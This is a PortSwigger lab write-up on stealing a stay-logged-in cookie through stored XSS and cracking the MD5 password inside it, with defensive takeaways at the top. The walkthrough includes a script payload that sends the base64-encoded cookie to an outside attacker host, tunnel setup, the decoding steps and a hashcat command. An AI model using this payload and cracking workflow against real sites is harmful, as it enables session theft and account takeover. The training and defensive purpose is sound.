# Offline password cracking

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The comment function rendered submitted markup, and the stay-logged-in cookie
held `username:md5(password)`. The recorded payload sent `document.cookie` to a
listener. Carlos's captured cookie decoded to his username and MD5 digest, an
online lookup returned `onceuponatime`, and the sign-in allowed the account
deletion.

## Defensive takeaways

- Encode comment content for its HTML context and use a Content Security
  Policy. Do not insert user input with an HTML or script sink.
- Keep password-derived values out of client cookies. Use opaque session
  identifiers stored on the server and set `HttpOnly` on session cookies.
- Store passwords with a slow, salted password hash. A fast unsalted digest
  falls to precomputed tables and online lookup services.

## Defensive references

- [Input validation and interpreter boundaries](../../../../defensive/techniques/input-boundaries.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Evidence handling and artifact review](../../../../defensive/techniques/evidence-handling.md)

<!-- /brain:report -->

> This lab stores the user's password hash in a cookie. It also contains an XSS
> vulnerability in the comment function. To solve the lab, obtain Carlos's
> stay-logged-in cookie and use it to crack his password. Then log in as
> `carlos` and delete his account from the My account page.
>
> Your credentials: `wiener:peter`
>
> Victim's username: `carlos`

---

## Map the comment function

### Inspect the rendered comments

Sign in with the attacker account and read the source of a post with comments.
The rendered comment places the author and body inside HTML elements.

```html
 <img src="/resources/images/avatarDefault.svg" class="avatar">                            <a id="author" href="http://test.com">test2</a> | 09 December 2026
                        </p>
                        <p>test1</p>
```

### The comment body is inserted into a paragraph

The body appears inside a `<p>` element. A test payload must escape that
context before it can add a script element. The record uses the comment form,
not the login form.

## Capture the cookie with an XSS payload

### Start a listener

The first attempt used a local HTTP server behind a Cloudflare tunnel.

```bash
python3 -m http.server 8080
cloudflared tunnel --url http://localhost:8080
```

The recorded payload creates an image request with the cookie in the URL.

```html
<script>fetch('https://hacker.thm/stealcookie=' + btoa(document.cookie));</script>
```

### Insert the payload

Submit the payload through the comment function.

### The victim did not reach the tunnel

The Cloudflare tunnel did not deliver Carlos's request. The recorded run
changed the payload URL to the PortSwigger exploit server. The exploit log then
showed Carlos's cookie.

```http
10.0.4.98       2026-12-10 13:09:04 +0000 "GET /exploit=c2VjcmV0PWF3ejFXVGZSWkM3SzVocnZ5MXBHY0s4VmVJRlpKNU1iOyBzdGF5LWxvZ2dlZC1pbj1ZMkZ5Ykc5ek9qSTJNekl6WXpFMlpEVm1OR1JoWW1abU0ySmlNVE0yWmpJME5qQmhPVFF6 HTTP/1.1" 404 "user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
```

### Decode the cookies

The request path carries a Base64 value. Decode it to read both cookies.

```bash
echo "c2VjcmV0PWF3ejFXVGZSWkM3SzVocnZ5MXBHY0s4VmVJRlpKNU1iOyBzdGF5LWxvZ2dlZC1pbj1ZMkZ5Ykc5ek9qSTJNekl6WXpFMlpEVm1OR1JoWW1abU0ySmlNVE0yWmpJME5qQmhPVFF6" | base64 -d
```

**Output**

```bash
secret=awz1WTfRZC7K5hrvy1pGcK8VeIFZJ5Mb; stay-logged-in=Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz
```

The `stay-logged-in` value is also Base64. Decode it again.

```bash
echo "Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz" | base64 -d
```

**Output**

```text
carlos:26323c16d5f4dabff3bb136f2460a943
```

### The cookie holds a fast password digest

The decoded value is the username and a 32-character MD5 digest. The digest is
unsalted, so the same candidate list works against it offline.

## Crack the hash

The recorded run tried a local wordlist first.

```bash
hashcat -m 0 -a 0 carlos.txt passwords.txt
```

The local list did not contain the password. The recorded run then used the
CrackStation lookup service.

```text
26323c16d5f4dabff3bb136f2460a943  md5 onceuponatime
```

## Sign in and delete the account

Log in as `carlos` with the recovered password and delete the account from the
My account page.

## Lab completion

The recovered password opened Carlos's account, and the account deletion
completed the lab.

## Related notes

- [Stored XSS](../../../techniques/xss/stored-xss.md)
- [Input validation and interpreter boundaries](../../../../defensive/techniques/input-boundaries.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Evidence handling and artifact review](../../../../defensive/techniques/evidence-handling.md)
